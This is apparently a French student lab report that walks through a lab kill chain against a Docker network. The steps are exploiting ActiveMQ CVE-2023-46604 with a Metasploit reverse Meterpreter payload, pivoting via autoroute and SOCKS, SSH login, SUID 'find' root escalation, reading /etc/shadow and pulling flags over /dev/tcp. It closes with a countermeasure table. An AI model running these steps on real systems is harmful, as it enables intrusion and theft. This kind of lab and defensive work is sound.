# TP6 - Exploitation et post-exploitation : entrer, pivoter, monter root

## Contexte et architecture du laboratoire

L'objectif de ce TP est de reproduire une chaîne d'attaque complète (*Kill Chain*) depuis la compromission d'un service exposé jusqu'au mouvement latéral dans un réseau interne isolé, suivi de l'élévation de privilèges (`root`) et de la proposition de contre-mesures défensives.

### Topologie réseau
* **Réseau exposé (DMZ) - `172.23.0.0/24`** :
  * `172.23.0.2` : Conteneur d'attaque (`tp6-attack` avec Metasploit).
  * `172.23.0.10` : Serveur **Apache ActiveMQ** (machine *dual-homed*, disposant d'une interface sur le réseau exposé et d'une autre sur le réseau interne).
* **Réseau interne - `172.24.0.0/24`** (injoignable directement depuis `172.23.0.2`) :
  * `172.24.0.3` : Serveur interne Linux (SSH).
  * `172.24.0.4` : Portail web intranet (`HTTP` port 80).
  * `172.24.0.5` : Base de données interne (`MySQL` port 3306).
  * `172.24.0.6` : Service interne hébergeant un flag (`TCP` port 8080).

> **Problématique :** *Jusqu'où un attaquant peut-il aller avec le premier serveur qu'il compromet, et où aurait-on pu l'arrêter ?*

---

## Démarrage de l'environnement

Après avoir démarré les conteneurs Docker via `docker compose up -d`, nous accédons au shell du conteneur d'attaque (`tp6-attack`) qui est volontairement isolé dans le réseau exposé (`172.23.0.0/24`).

---

## Mission 0 - Identifier le service exposé et sa version

### 1. Énumération réseau et web
Un scan Nmap ciblé sur le port `61616` (hors du top 1000 des ports par défaut) révèle le protocole **Apache ActiveMQ OpenWire transport** en version **5.17.3**.

![Démarrage Docker et scan Nmap](images/1.png)

La connexion à la console d'administration web sur le port `28161` (mappé vers le port `8161` du conteneur) avec les identifiants par défaut (`admin` / `admin`) ainsi qu'une requête `curl` confirment la version exacte du broker : **Apache ActiveMQ 5.17.3**.

![Console d'administration ActiveMQ](images/2.png)

![Confirmation de la version via curl](images/17.png)

### 2. Recherche de vulnérabilité (CVE & KEV)
Une recherche dans Metasploit (`search activemq`) ainsi que dans les bases de vulnérabilités (NVD / catalogue KEV de la CISA) permet d'associer cette version à une faille critique :

* **Service et version :** Apache ActiveMQ `5.17.3` (protocole OpenWire sur le port `61616`).
* **CVE associée :** **CVE-2023-46604** (Exécution de code à distance sans authentification par désérialisation non sécurisée dans OpenWire).
* **Score CVSS v3.1 :** **10.0 (Critique)**.
* **Statut CISA KEV :** Inscrite au catalogue *Known Exploited Vulnerabilities* depuis novembre 2023 et activement exploitée dans la nature, notamment par des groupes de ransomwares (comme *HelloKitty* ou *LockBit*).

![Recherche du module Metasploit](images/3.png)

---

## Mission 1 - Obtenir une session sur le service exposé

### 1. Mécanisme de la faille
Le protocole OpenWire (port `61616`) désérialise des objets envoyés par le client sans validation stricte. La faille **CVE-2023-46604** permet de forcer le broker à instancier la classe Spring `ClassPathXmlApplicationContext` en lui passant une URL contrôlée par l'attaquant. ActiveMQ télécharge alors un fichier XML malveillant via HTTP et exécute les commandes système qu'il contient.

### 2. Configuration et exploitation dans Metasploit
* Module utilisé : `exploit/multi/misc/apache_activemq_rce_cve_2023_46604`
* Cible (`TARGET`) : `1` (Linux)
* Payload : `cmd/linux/http/x64/meterpreter/reverse_tcp` (un payload *staged* HTTP est requis car le serveur cible doit télécharger le binaire via le serveur web temporaire ouvert par Metasploit).
* Paramètres réseau : `RHOSTS=172.23.0.10`, `RPORT=61616`, `LHOST=172.23.0.2`, `FETCH_SRVHOST=172.23.0.2`, `FETCH_SRVPORT=8080`.

![Configuration de l'exploit CVE-2023-46604](images/4.png)

L'exécution de l'exploit ouvre une session **Meterpreter**. Les commandes `sysinfo` et `getuid` confirment que nous sommes compromis sur la machine `activemq` avec les privilèges les plus élevés (`root`).

![Obtention de la session Meterpreter](images/5.png)

![Vérification de l'identité root](images/6.png)

---

## Mission 2 - Router le réseau interne et le scanner

### 1. Principe du pivot (*Dual-Homed Host*)
Le conteneur d'attaque (`172.23.0.2`) n'a aucune route directe vers le réseau interne `172.24.0.0/24`. En revanche, le serveur `activemq` compromis possède deux cartes réseau (`172.23.0.10` et `172.24.0.10`) et sert donc de **pivot** entre les deux zones.

### 2. Ajout de la route et scan interne
À l'aide du module `post/multi/manage/autoroute` sur notre session Meterpreter, nous ajoutons la route vers le sous-réseau `172.24.0.0/24` dans la table de routage interne de Metasploit.

![Configuration d'autoroute](images/7.png)

Nous utilisons ensuite le scanner TCP intégré à Metasploit (`auxiliary/scanner/portscan/tcp`) pour découvrir les services internes à travers la session pivot :
* `172.24.0.4:80` (Serveur Web / Intranet)
* `172.24.0.5:3306` (Base de données MySQL)
* `172.24.0.6:8080` (Service applicatif interne)
* *(Ainsi que `172.24.0.3:22` pour le serveur SSH interne).*

![Scan de ports sur le réseau interne](images/8.png)

---

## Mission 3 - Entrer sur le serveur interne et énumérer les droits

### 1. Connexion SSH via le pivot
Grâce à la route mise en place, nous utilisons le module `auxiliary/scanner/ssh/ssh_login` pour nous authentifier sur le serveur interne `172.24.0.3` avec les identifiants compromis (`jump` / `jump3r!`). *(Note : une première tentative a échoué suite à une perte du canal Meterpreter avant de réussir sur la session active suivante).*

![Tentative initiale de connexion SSH](images/9.png)

![Connexion SSH réussie sur 172.24.0.3](images/10.png)

### 2. Énumération locale et recherche des binaires SUID
Une fois dans la session SSH (`sessions -i 3`), l'énumération (`whoami`, `id`, `hostname`, `uname -a`, `/etc/passwd`) confirme que nous sommes connectés en tant que simple utilisateur non privilégié `jump` (`uid=1000`) sur la machine `internal`.

![Énumération sur le serveur interne](images/11.png)

La recherche des fichiers possédant le bit **SUID** (`find / -perm -4000 2>/dev/null`) permet d'identifier un binaire anormalement configuré avec ce droit spécial : **`/usr/bin/find`** (appartenant à `root`).

---

## Mission 4 - Élévation de privilèges (`root`) via SUID et accès à la base de données

### 1. Mécanisme de l'escalade via GTFOBins (`find`)
Un binaire doté du bit **SUID** (`-rwsr-xr-x`) s'exécute avec l'UID effectif (`euid`) de son propriétaire (`root`) et non celui de l'utilisateur qui le lance (`jump`). 
D'après le référentiel **GTFOBins**, l'option `-exec` de `find` permet d'exécuter une commande arbitraire. En invoquant un shell avec l'option `-p` (`find . -exec /bin/sh -p \; -quit`), le shell conserve l'EUID `0` (`root`) au lieu de le réinitialiser à l'UID réel (`1000`).

La lecture de la première ligne de `/etc/shadow` (`head -n 1 /etc/shadow`) prouve l'accès complet en lecture aux fichiers sensibles du système en tant que `root`.

![Lecture de /etc/shadow et gestion des sessions](images/13.png)

### 2. Extraction des données de la base MySQL interne
De retour dans Metasploit (`background`), nous utilisons le module `auxiliary/admin/mysql/mysql_sql` à travers la route pivot pour interroger la base de données `172.24.0.5:3306` (`root` / `int3rnal`) avec la requête `select * from corpdb.secrets`.

* **Flag Base de données :** `FLAG{deep_dive_db_access}`

![Extraction du flag dans la base MySQL](images/14.png)

---

## Mission 5 - Récupérer le flag du service interne (`172.24.0.6:8080`)

Le service interne `172.24.0.6:8080` est joignable depuis le segment interne `172.24.0.0/24`. Depuis la session interactive sur le serveur interne (`172.24.0.3`), nous ouvrons un socket TCP natif en Bash via `/dev/tcp` sans avoir besoin de `curl` ou `nc` :

```bash
exec 3<>/dev/tcp/172.24.0.6/8080
cat <&3
```

*(Note : une requête similaire a également été validée via un script Perl one-liner depuis le pivot).*

* **Flag Mouvement latéral :** `FLAG{lateral_movement_success}`

![Récupération du flag via /dev/tcp](images/15.png)

![Validation alternative via socket TCP](images/12.png)

---

## Défi complémentaire - Accès au portail interne via Proxy SOCKS5

### 1. Mise en place du proxy SOCKS
Contrairement à `autoroute` qui ne route que le trafic généré à l'intérieur de Metasploit, le module `auxiliary/server/socks_proxy` (version 5, port `1080`) expose un tunnel local permettant à n'importe quel outil externe du conteneur (`curl`, navigateur, `nmap`, etc.) de traverser la session Meterpreter.

Depuis le conteneur d'attaque, nous interrogeons le portail web interne `172.24.0.4:80` :

```bash
curl --socks5-hostname 127.0.0.1:1080 http://172.24.0.4/
```

![Accès au portail intranet via SOCKS5](images/16.png)

### 2. Informations extraites et exploitation par un attaquant
* **Titre de la page :** `INTERNAL CORP PORTAL` (*Acme Corp - Intranet*).
* **Contenu extrait :** Table des employés contenant leurs noms, rôles/postes et extensions téléphoniques internes.
* **Usages malveillants possibles :**
  1. **Spear-phishing / Ingénierie sociale ciblée :** Usurper l'identité d'un responsable ou du support IT en utilisant les vrais noms, fonctions et numéros d'extension pour soutirer des identifiants ou faire exécuter une charge utile.
  2. **Cartographie des cibles à haute valeur (*Target Profiling*) :** Identifier les administrateurs système, responsables financiers ou dirigeants afin de concentrer les attaques de pulvérisation de mots de passe (*password spraying*) sur les comptes les plus privilégiés.

---

## Bonus - Comparaison avec un scanner de vulnérabilités (`Nuclei`)

Nous avons exécuté le scanner **Nuclei** depuis l'hôte Kali directement sur les ports `61616` et `8161` de `172.23.0.10`.

![Scan Nuclei pour CVE-2023-46604](images/18.png)

![Scan Nuclei sur la console web ActiveMQ](images/19.png)

### Analyse comparative
* **Ce que Nuclei a détecté :**
  * Sur le port `61616` : Détection critique de la vulnérabilité **`CVE-2023-46604`**.
  * Sur le port `8161` : Détection d'une seconde vulnérabilité élevée (**`CVE-2022-41678`** sur l'API Jolokia).
* **Ce que Nuclei n'a pas fait :** Il n'a ouvert aucune session interactive, n'a pas mis en place de pivot vers le réseau interne et n'a pas réalisé d'élévation de privilèges.
* **Conclusion :** Le scanner identifie et qualifie la porte d'entrée (*vulnérabilité*), mais c'est l'exploitation manuelle et la post-exploitation qui permettent d'évaluer l'impact réel sur le système d'information. De plus, sans ciblage précis des ports `8161` et `61616`, un scan générique passe à côté du service.

---

## Mission 6 - Stratégie de défense et risques résiduels

### 1. Synthèse des parades et risques résiduels par étape

| Étape de l'attaque | Cause racine | Parade technique (en anglais) | Risque résiduel |
| :--- | :--- | :--- | :--- |
| **1. RCE sur le service exposé** | Broker ActiveMQ `5.17.3` obsolète et port OpenWire `61616` exposé. | **Patch Management & Attack Surface Reduction** (mise à jour vers $\ge 5.18.3$, restriction d'accès au port `61616` par pare-feu/VPN). | Vulnérabilité **Zero-day** non encore patchée sur un service devant rester accessible métier, ou délai d'application des correctifs (*patch window*). |
| **2. Pivot vers le réseau interne** | Machine compromise *dual-homed* sans aucun filtrage entre la DMZ (`172.23.0.0/24`) et le LAN (`172.24.0.0/24`). | **Network Segmentation & Zero-Trust Microsegmentation** (pare-feu inter-zones avec politique *Default Deny*, interdiction des flux initiés depuis la DMZ vers l'interne). | **Flux légitimes autorisés** (ex. : le serveur applicatif en DMZ a besoin de requêter la base de données interne sur le port `3306`, permettant un détournement applicatif). |
| **3. Accès SSH sur le serveur interne** | Mot de passe faible (`jump3r!`) et authentification par mot de passe autorisée sans second facteur. | **Strong Authentication & Multi-Factor Authentication (MFA)** (authentification par clés SSH uniquement, déploiement du MFA, restriction par IP source / Bastion, `fail2ban`). | **Vol de clé privée SSH** ou détournement d'une session déjà authentifiée (*Session Hijacking*) depuis le poste d'un administrateur légitime. |
| **4. Élévation de privilèges (`root`)** | Bit SUID positionné sur le binaire `/usr/bin/find`. | **Principle of Least Privilege (PoLP) & SUID Auditing** (suppression du bit SUID sur `find`, audit régulier des permissions spéciales, utilisation de `sudo` granulaire ou des *Linux Capabilities*). | Mauvaise configuration des règles `sudo`, vulnérabilité **kernel** locale (*Local Privilege Escalation*), ou exposition de secrets dans des scripts cron/variables d'environnement. |

### 2. Questions de synthèse (Préparation examen)

* **Comment une version exposée mène-t-elle à une session Metasploit ?**
  L'identification précise du service et de son numéro de version (via Nmap ou bannière HTTP) permet de rechercher les failles connues associées dans les bases CVE/NVD. Si une vulnérabilité de type RCE (*Remote Code Execution*) existe (ici `CVE-2023-46604`), un module d'exploitation dédié dans Metasploit automatise l'envoi de la charge malveillante et associe un *payload* (ex. : Meterpreter) qui établit une connexion inverse (*reverse shell*) vers l'attaquant.
* **Différence entre `route`, `autoroute` et `socks_proxy` dans Metasploit :**
  * `route` : Commande manuelle permettant d'ajouter ou supprimer statiquement une route dans la table interne de Metasploit vers une session donnée.
  * `autoroute` (`post/multi/manage/autoroute`) : Module de post-exploitation qui détecte automatiquement les interfaces réseau de la machine compromise et ajoute les routes correspondantes dans Metasploit.
  * `socks_proxy` (`auxiliary/server/socks_proxy`) : Crée un serveur proxy SOCKS local qui encapsule le trafic de **programmes externes à Metasploit** (comme `curl`, `firefox` ou `proxychains`) pour les faire transiter par les routes actives de Metasploit.
